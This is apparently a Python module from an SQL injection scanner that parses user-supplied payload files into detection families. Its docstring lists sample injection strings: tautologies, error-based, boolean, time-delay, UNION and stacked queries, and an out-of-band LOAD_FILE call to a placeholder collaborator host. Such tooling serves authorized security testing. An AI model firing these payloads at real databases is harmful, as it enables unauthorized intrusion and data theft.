"""
SQLReconX v4.1 — Custom Payload Loader

Loads user-supplied payloads from a .txt file into the PayloadRegistry.

File format (one payload per line):
------------------------------------
# Lines starting with # are comments — ignored
# Empty lines are ignored

# Raw payloads → added to the "error" family (tested as-is)
' OR 1=1-- -
' AND 1=2-- -

# Prefix with family: to target a specific detection type:
error:' AND extractvalue(1,concat(0x7e,version()))-- -
boolean:1' AND '1'='1
boolean:1' AND '1'='2
time:1' AND SLEEP(5)-- -
time:1'; WAITFOR DELAY '0:0:5'-- -
union:' UNION SELECT NULL,NULL-- -
stacked:1'; SELECT SLEEP(0)-- -
header:' OR '1'='1
json:' OR '1'='1
xml:' OR '1'='1
oob:' UNION SELECT LOAD_FILE('\\\\\\\\COLLABORATOR\\\\a')-- -

Supported families:
  error, boolean, time, union, stacked, oob, header,
  json, xml, second_order, post_body
------------------------------------
"""
from __future__ import annotations
from pathlib import Path
from typing import List, Tuple
from structlog import get_logger

logger = get_logger(__name__)

SUPPORTED_FAMILIES = {
    "error", "boolean", "time", "union", "stacked",
    "oob", "header", "json", "xml", "second_order", "post_body",
}

# Context defaults per family (so boolean detectors can pick true/false pairs)
FAMILY_CONTEXT_DEFAULTS = {
    "error":       "string",
    "boolean":     "true",   # custom boolean payloads default to "true" context
    "time":        "time",
    "union":       "union_null",
    "stacked":     "stacked",
    "oob":         "oob",
    "header":      "header",
    "json":        "json",
    "xml":         "xml",
    "second_order": "second_order",
    "post_body":   "string",
}


def parse_payload_file(path: str | Path) -> List[Tuple[str, str]]:
    """
    Parse a custom payload .txt file.

    Returns a list of (family, payload_string) tuples.
    Payloads without a family prefix default to the "error" family.

    Raises:
        FileNotFoundError: if the file does not exist
        ValueError: if the file is empty or contains only comments
    """
    path = Path(path)
    if not path.exists():
        raise FileNotFoundError(f"Payload file not found: {path}")

    entries: List[Tuple[str, str]] = []
    skipped = 0
    line_num = 0

    for raw_line in path.read_text(encoding="utf-8", errors="replace").splitlines():
        line_num += 1
        line = raw_line.strip()

        # Skip comments and blank lines
        if not line or line.startswith("#"):
            continue

        # Check for family prefix: "family:payload"
        if ":" in line:
            prefix, _, rest = line.partition(":")
            prefix = prefix.strip().lower()
            payload = rest.strip()

            if prefix in SUPPORTED_FAMILIES:
                if not payload:
                    logger.warning("custom_payload_empty_value",
                                   line=line_num, raw=raw_line)
                    skipped += 1
                    continue
                entries.append((prefix, payload))
                continue
            # Not a known family prefix — treat the whole line as a raw payload
            # (e.g. "http://..." or "mysql:something" where mysql isn't a family)

        # No valid prefix → default to "error" family
        entries.append(("error", line))

    if not entries:
        raise ValueError(
            f"Payload file '{path}' contains no usable payloads "
            f"({line_num} lines read, {skipped} skipped)"
        )

    logger.info("custom_payloads_parsed",
                file=str(path), count=len(entries), skipped=skipped)
    return entries


def validate_payload_file(path: str | Path) -> Tuple[bool, str]:
    """
    Validate a payload file without loading it.
    Returns (is_valid, message).
    """
    try:
        entries = parse_payload_file(path)
        families = {}
        for fam, _ in entries:
            families[fam] = families.get(fam, 0) + 1
        breakdown = ", ".join(f"{k}:{v}" for k, v in sorted(families.items()))
        return True, f"{len(entries)} payloads loaded ({breakdown})"
    except FileNotFoundError as e:
        return False, str(e)
    except ValueError as e:
        return False, str(e)
    except Exception as e:
        return False, f"Parse error: {e}"
